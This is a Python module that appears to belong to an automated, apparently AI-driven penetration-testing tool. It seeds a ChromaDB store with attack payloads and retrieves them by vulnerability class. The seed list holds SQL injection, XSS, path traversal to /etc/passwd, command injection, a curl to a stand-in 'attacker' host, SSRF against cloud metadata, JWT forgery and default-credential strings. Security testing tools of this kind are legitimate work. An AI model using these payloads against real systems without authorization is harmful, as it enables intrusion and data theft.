"""
app/services/rag_payloads.py

RAG payload repository (spec Section 5.3) backed by ChromaDB. Stores a seed set of
attack payloads and retrieves the most relevant ones for a query/vuln-class — so
the planner/analyst can pull concrete payloads instead of inventing them.

Uses a dependency-free, deterministic hashed bag-of-words embedding so it works
fully offline (no model download). Swap in a real embedding function later without
changing callers.
"""

import hashlib
from typing import Optional

import chromadb

_DIM = 256


def _embed(docs) -> list[list[float]]:
    out = []
    for doc in docs:
        v = [0.0] * _DIM
        norm = str(doc).lower().replace("/", " ").replace("'", " ").replace("=", " ")
        for tok in norm.split():
            v[int(hashlib.md5(tok.encode()).hexdigest(), 16) % _DIM] += 1.0
        out.append(v)
    return out


class _HashEmbedding:
    """ChromaDB-compatible offline embedding function."""
    def __call__(self, input): return _embed(input)
    def embed_documents(self, input): return _embed(input)
    def embed_query(self, input): return _embed(input if isinstance(input, list) else [input])
    def name(self): return "hashemb"
    @staticmethod
    def build_from_config(cfg): return _HashEmbedding()
    def get_config(self): return {}


SEED_PAYLOADS = [
    ("sqli", "' OR 1=1-- union select null,null-- boolean and error based sql injection"),
    ("sqli", "1' AND SLEEP(5)-- time-based blind sql injection"),
    ("sqli", "admin'-- authentication bypass sql injection login"),
    ("xss", "<script>alert(document.domain)</script> reflected xss"),
    ("xss", "<img src=x onerror=alert(1)> html attribute xss"),
    ("xss", "\"><svg/onload=alert(1)> attribute breakout xss"),
    ("lfi", "../../../../etc/passwd path traversal local file inclusion"),
    ("lfi", "php://filter/convert.base64-encode/resource=index.php lfi wrapper"),
    ("rce", "; id || whoami command injection"),
    ("rce", "$(curl http://attacker/x) command substitution rce"),
    ("ssrf", "http://169.254.169.254/latest/meta-data/ ssrf cloud metadata"),
    ("ssrf", "http://localhost:6379 ssrf internal service redis"),
    ("idor", "increment or swap object id in /api/resource/{id} idor bola access control"),
    ("idor", "replace user uuid with victim uuid to read another user record idor"),
    ("auth", "none algorithm jwt forged token authentication bypass"),
    ("auth", "default credentials admin:admin weak authentication"),
]


class PayloadRAG:
    def __init__(self):
        self._client = chromadb.EphemeralClient()
        self._col = self._client.get_or_create_collection(
            "payloads", embedding_function=_HashEmbedding()
        )
        if self._col.count() == 0:
            self._col.add(
                ids=[str(i) for i in range(len(SEED_PAYLOADS))],
                documents=[text for _, text in SEED_PAYLOADS],
                metadatas=[{"category": cat} for cat, _ in SEED_PAYLOADS],
            )

    def query(self, text: str, category: Optional[str] = None, n: int = 5) -> list[dict]:
        kwargs = {"query_texts": [text], "n_results": n}
        if category:
            kwargs["where"] = {"category": category}
        r = self._col.query(**kwargs)
        docs = (r.get("documents") or [[]])[0]
        metas = (r.get("metadatas") or [[]])[0]
        dists = (r.get("distances") or [[]])[0]
        return [
            {"payload": d, "category": (m or {}).get("category"), "distance": dist}
            for d, m, dist in zip(docs, metas, dists)
        ]

    def add_payload(self, text: str, category: str) -> int:
        new_id = str(self._col.count())
        self._col.add(ids=[new_id], documents=[text], metadatas=[{"category": category}])
        return int(new_id)


_rag: Optional[PayloadRAG] = None


def get_rag() -> PayloadRAG:
    global _rag
    if _rag is None:
        _rag = PayloadRAG()
    return _rag
